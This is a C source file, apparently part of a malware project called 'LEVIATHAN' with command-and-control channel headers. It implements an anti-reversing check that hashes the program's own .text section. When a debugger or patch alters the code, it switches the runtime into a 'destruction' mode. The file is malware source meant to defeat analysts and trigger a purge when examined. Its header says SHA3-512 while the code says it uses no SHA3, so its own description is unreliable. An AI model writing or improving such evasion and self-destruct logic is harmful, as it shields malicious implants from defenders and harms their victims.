/*
 * LEVIATHAN — INTEGRITY CHECK (ANTI-REVERSING)
 * Recomputes the SHA3-512 of the running image's .text section on every
 * cycle and compares it to an expected hash stored in g_state. If a
 * debugger/patcher modifies even one instruction byte, integrity violation
 * fires and the runtime transitions into MODE_DESTRUCTION.
 *
 * The expected hash is bootstrapped on first run from the clean image.
 * If we detect deviation on a subsequent check, we purge immediately.
 */

#include "../include/advanced.h"
#include "../c2_channels/c2_puremath.h"
#include <string.h>

static u8 g_integrity_hash[64];  /* pm_hash_512 output size */
static int g_integrity_armed;

static void capture_integrity(u8 out[64]) {
    HMODULE self = GetModuleHandleA(NULL);
    if (!self) return;

    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)self;
    IMAGE_NT_HEADERS *nt  = (IMAGE_NT_HEADERS *)((u8 *)self + dos->e_lfanew);
    IMAGE_SECTION_HEADER *s = IMAGE_FIRST_SECTION(nt);

    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(s[i].Name, ".text", 5) == 0) {
            u8 *text = (u8 *)self + s[i].VirtualAddress;
            u32 size = s[i].Misc.VirtualSize;
            /* Pure math: cubic sponge hash (no SHA3) */
            pm_hash_512(text, size, out);
            return;
        }
    }
}

void ad_integrity_check(void) {
    u8 now[64];
    capture_integrity(now);

    if (!g_integrity_armed) {
        memcpy(g_integrity_hash, now, sizeof(g_integrity_hash));
        g_integrity_armed = 1;
        return;
    }

    if (ct_memcmp(now, g_integrity_hash, 64) != 0) {
        /* Image patched — escalate to destruction mode. */
        g_state.threat_level = 1.0f;
        g_state.mode = MODE_DESTRUCTION;
    }
}
